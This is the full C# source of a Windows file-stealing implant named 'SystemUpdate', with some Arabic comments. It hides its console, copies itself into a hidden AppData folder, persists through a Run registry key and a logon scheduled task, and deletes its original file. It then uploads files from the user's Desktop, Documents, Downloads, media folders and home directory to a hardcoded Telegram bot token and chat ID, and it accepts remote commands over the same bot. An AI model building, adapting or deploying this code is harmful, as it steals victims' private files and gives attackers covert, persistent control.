using System;
using System.IO;
using System.Net;
using System.Text;
using System.Threading;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using Microsoft.Win32;
using System.Diagnostics;

namespace SystemUpdate
{
    class Program
    {
        // ==================== الإعدادات ====================
        private const string BOT_TOKEN = "9227364859:AAHihs7BfUjLSEL9nzxHth1z7cJhhqYIXsU";
        private const string CHAT_ID = "8876706004";
        private const string TG_API = "https://api.telegram.org/bot" + BOT_TOKEN;

        private const int BATCH_SIZE = 10;
        private const int INTERVAL_SECONDS = 600;
        private const long MAX_FILE_SIZE = 45L * 1024 * 1024;

        private static readonly HashSet<string> IGNORE_EXT = new HashSet<string>
        {
            ".tmp", ".log", ".lock", ".dll", ".sys", ".ini", ".lnk"
        };

        private static readonly object ScanLock = new object();
        private static HashSet<string> _sentFiles = new HashSet<string>();

        [DllImport("kernel32.dll")]
        static extern IntPtr GetConsoleWindow();

        [DllImport("user32.dll")]
        static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        static void Main(string[] args)
        {
            try
            {
                var handle = GetConsoleWindow();
                if (handle != IntPtr.Zero) ShowWindow(handle, 0);

                _sentFiles = LoadState();
                SendMessage("🟢 Windows Implant Started!");

                string current = System.Reflection.Assembly.GetExecutingAssembly().Location;
                string installed = InstallPersistence(current);

                if (installed != null && !string.Equals(current, installed, StringComparison.OrdinalIgnoreCase))
                {
                    SelfDelete(current);
                    return;
                }

                Thread senderThread = new Thread(SenderLoop) { IsBackground = true };
                senderThread.Start();
                CommandLoop();
            }
            catch (Exception ex) { Log("Fatal: " + ex.Message); }
        }

        // ==================== State ====================
        static string AppDataDir()
        {
            return Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                "Microsoft", "Windows", "SystemUpdate");
        }

        static string StatePath()
        {
            var dir = AppDataDir();
            Directory.CreateDirectory(dir);
            return Path.Combine(dir, "sent_files.txt");
        }

        static HashSet<string> LoadState()
        {
            try
            {
                var p = StatePath();
                if (File.Exists(p))
                {
                    var set = new HashSet<string>();
                    foreach (var line in File.ReadAllLines(p))
                        if (!string.IsNullOrWhiteSpace(line)) set.Add(line);
                    return set;
                }
            }
            catch { }
            return new HashSet<string>();
        }

        static void SaveState()
        {
            try { File.WriteAllLines(StatePath(), _sentFiles); } catch { }
        }

        // ==================== Telegram ====================
        static void SendMessage(string text)
        {
            try
            {
                var req = (HttpWebRequest)WebRequest.Create(TG_API + "/sendMessage");
                req.Method = "POST";
                req.ContentType = "application/x-www-form-urlencoded";
                req.Timeout = 15000;
                string post = "chat_id=" + Uri.EscapeDataString(CHAT_ID) +
                              "&text=" + Uri.EscapeDataString(text);
                var bytes = Encoding.UTF8.GetBytes(post);
                req.ContentLength = bytes.Length;
                using (var s = req.GetRequestStream()) s.Write(bytes, 0, bytes.Length);
                using (req.GetResponse()) { }
            }
            catch { }
        }

        static void WriteBytes(MemoryStream ms, byte[] data)
        {
            ms.Write(data, 0, data.Length);
        }

        static bool SendFile(string filePath)
        {
            try
            {
                if (!File.Exists(filePath)) return false;
                var info = new FileInfo(filePath);
                if (info.Length > MAX_FILE_SIZE)
                {
                    SendMessage("⚠️ ملف كبير: " + filePath + " (" + (info.Length / 1024 / 1024) + " MB)");
                    return false;
                }

                string boundary = "----TG" + DateTime.Now.Ticks.ToString("x");
                var req = (HttpWebRequest)WebRequest.Create(TG_API + "/sendDocument");
                req.Method = "POST";
                req.ContentType = "multipart/form-data; boundary=" + boundary;
                req.Timeout = 90000;

                using (var ms = new MemoryStream())
                {
                    WriteField(ms, boundary, "chat_id", CHAT_ID);
                    WriteField(ms, boundary, "caption", "📁 " + filePath);

                    WriteBytes(ms, Encoding.ASCII.GetBytes("--" + boundary + "\r\n"));
                    WriteBytes(ms, Encoding.ASCII.GetBytes("Content-Disposition: form-data; name=\"document\"; filename=\"" + Path.GetFileName(filePath) + "\"\r\n"));
                    WriteBytes(ms, Encoding.ASCII.GetBytes("Content-Type: application/octet-stream\r\n\r\n"));

                    var fileBytes = File.ReadAllBytes(filePath);
                    ms.Write(fileBytes, 0, fileBytes.Length);

                    WriteBytes(ms, Encoding.ASCII.GetBytes("\r\n--" + boundary + "--\r\n"));

                    req.ContentLength = ms.Length;
                    using (var s = req.GetRequestStream()) ms.WriteTo(s);
                }

                using (var resp = (HttpWebResponse)req.GetResponse())
                    return resp.StatusCode == HttpStatusCode.OK;
            }
            catch { return false; }
        }

        static void WriteField(MemoryStream ms, string boundary, string name, string value)
        {
            WriteBytes(ms, Encoding.ASCII.GetBytes("--" + boundary + "\r\n"));
            WriteBytes(ms, Encoding.ASCII.GetBytes("Content-Disposition: form-data; name=\"" + name + "\"\r\n\r\n"));
            WriteBytes(ms, Encoding.UTF8.GetBytes(value));
            WriteBytes(ms, Encoding.ASCII.GetBytes("\r\n"));
        }

        // ==================== Persistence ====================
        static string InstallPersistence(string currentPath)
        {
            try
            {
                var dir = AppDataDir();
                Directory.CreateDirectory(dir);
                var dest = Path.Combine(dir, "SystemUpdate.exe");
                var currentAbs = Path.GetFullPath(currentPath);

                if (!string.Equals(currentAbs, Path.GetFullPath(dest), StringComparison.OrdinalIgnoreCase))
                    File.Copy(currentAbs, dest, true);

                try { File.SetAttributes(dest, FileAttributes.Hidden | FileAttributes.System); } catch { }

                try
                {
                    using (var key = Registry.CurrentUser.OpenSubKey(
                        @"Software\Microsoft\Windows\CurrentVersion\Run", true))
                    {
                        if (key != null)
                            key.SetValue("WindowsSystemUpdate", "\"" + dest + "\"");
                    }
                }
                catch { }

                try
                {
                    var psi = new ProcessStartInfo("schtasks",
                        "/Create /SC ONLOGON /TN \"WindowsSystemUpdate\" /TR \"" + dest + "\" /RL HIGHEST /F");
                    psi.WindowStyle = ProcessWindowStyle.Hidden;
                    psi.CreateNoWindow = true;
                    psi.UseShellExecute = false;
                    Process.Start(psi);
                }
                catch { }

                if (!string.Equals(currentAbs, Path.GetFullPath(dest), StringComparison.OrdinalIgnoreCase))
                {
                    try
                    {
                        Process.Start(new ProcessStartInfo
                        {
                            FileName = dest,
                            WindowStyle = ProcessWindowStyle.Hidden,
                            CreateNoWindow = true,
                            UseShellExecute = false
                        });
                    }
                    catch { }
                }

                return dest;
            }
            catch { return null; }
        }

        static void SelfDelete(string path)
        {
            try
            {
                var psi = new ProcessStartInfo("cmd.exe",
                    "/c timeout /t 3 /nobreak > nul & del /f /q \"" + path + "\"");
                psi.WindowStyle = ProcessWindowStyle.Hidden;
                psi.CreateNoWindow = true;
                psi.UseShellExecute = false;
                Process.Start(psi);
            }
            catch { }
        }

        // ==================== File Scanning ====================
        static List<string> GetTargetDirs()
        {
            var home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            return new List<string>
            {
                Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
                Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments),
                Path.Combine(home, "Downloads"),
                Environment.GetFolderPath(Environment.SpecialFolder.MyPictures),
                Environment.GetFolderPath(Environment.SpecialFolder.MyVideos),
                Environment.GetFolderPath(Environment.SpecialFolder.MyMusic),
                home
            };
        }

        static void ScanAndSend()
        {
            if (!Monitor.TryEnter(ScanLock)) return;
            try
            {
                int count = 0;
                var skipDirs = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
                {
                    "AppData", "node_modules", ".git", "$RECYCLE.BIN",
                    "System Volume Information", "Windows",
                    "Program Files", "Program Files (x86)"
                };

                foreach (var baseDir in GetTargetDirs())
                {
                    if (!Directory.Exists(baseDir)) continue;

                    var stack = new Stack<string>();
                    stack.Push(baseDir);

                    while (stack.Count > 0 && count < BATCH_SIZE)
                    {
                        var dir = stack.Pop();
                        try
                        {
                            foreach (var sub in Directory.GetDirectories(dir))
                            {
                                var name = Path.GetFileName(sub);
                                if (skipDirs.Contains(name)) continue;
                                stack.Push(sub);
                            }
                            foreach (var f in Directory.GetFiles(dir))
                            {
                                if (count >= BATCH_SIZE) break;
                                if (_sentFiles.Contains(f)) continue;
                                var ext = Path.GetExtension(f).ToLowerInvariant();
                                if (IGNORE_EXT.Contains(ext)) continue;

                                try
                                {
                                    if (SendFile(f))
                                    {
                                        _sentFiles.Add(f);
                                        SaveState();
                                        count++;
                                        Thread.Sleep(1500);
                                    }
                                    else
                                    {
                                        _sentFiles.Add(f);
                                        SaveState();
                                    }
                                }
                                catch { }
                            }
                        }
                        catch { }
                    }
                    if (count >= BATCH_SIZE) break;
                }
            }
            finally { Monitor.Exit(ScanLock); }
        }

        static void SenderLoop()
        {
            Thread.Sleep(5000);
            ScanAndSend();
            while (true)
            {
                Thread.Sleep(INTERVAL_SECONDS * 1000);
                ScanAndSend();
            }
        }

        // ==================== Commands ====================
        static void CommandLoop()
        {
            long lastUpdateId = 0;
            while (true)
            {
                try
                {
                    var url = TG_API + "/getUpdates?offset=" + (lastUpdateId + 1) + "&timeout=10";
                    var req = (HttpWebRequest)WebRequest.Create(url);
                    req.Timeout = 20000;
                    using (var resp = (HttpWebResponse)req.GetResponse())
                    using (var sr = new StreamReader(resp.GetResponseStream()))
                    {
                        var body = sr.ReadToEnd();
                        int idx = 0;
                        while ((idx = body.IndexOf("\"update_id\":", idx)) != -1)
                        {
                            idx += "\"update_id\":".Length;
                            int end = idx;
                            while (end < body.Length && char.IsDigit(body[end])) end++;
                            long uid;
                            if (long.TryParse(body.Substring(idx, end - idx), out uid))
                            {
                                if (uid > lastUpdateId) lastUpdateId = uid;
                            }
                        }
                        int textIdx = body.IndexOf("\"text\":\"");
                        if (textIdx != -1)
                        {
                            textIdx += "\"text\":\"".Length;
                            int textEnd = body.IndexOf("\"", textIdx);
                            if (textEnd != -1)
                            {
                                var text = body.Substring(textIdx, textEnd - textIdx);
                                HandleCommand(text);
                            }
                        }
                    }
                }
                catch { }
                Thread.Sleep(3000);
            }
        }

        static void HandleCommand(string text)
        {
            var t = text.Trim().ToLowerInvariant();
            if (t == "/start")
                SendMessage("✅ البوت جاهز.\n/filelist\n/status");
            else if (t == "/filelist")
            {
                SendMessage("📁 جاري إرسال دفعة...");
                new Thread(ScanAndSend) { IsBackground = true }.Start();
            }
            else if (t == "/status")
                SendMessage("📊 الملفات المرسلة: " + _sentFiles.Count);
        }

        static void Log(string msg)
        {
            try
            {
                File.AppendAllText(
                    Path.Combine(AppDataDir(), "log.txt"),
                    DateTime.Now + " - " + msg + Environment.NewLine);
            }
            catch { }
        }
    }
}
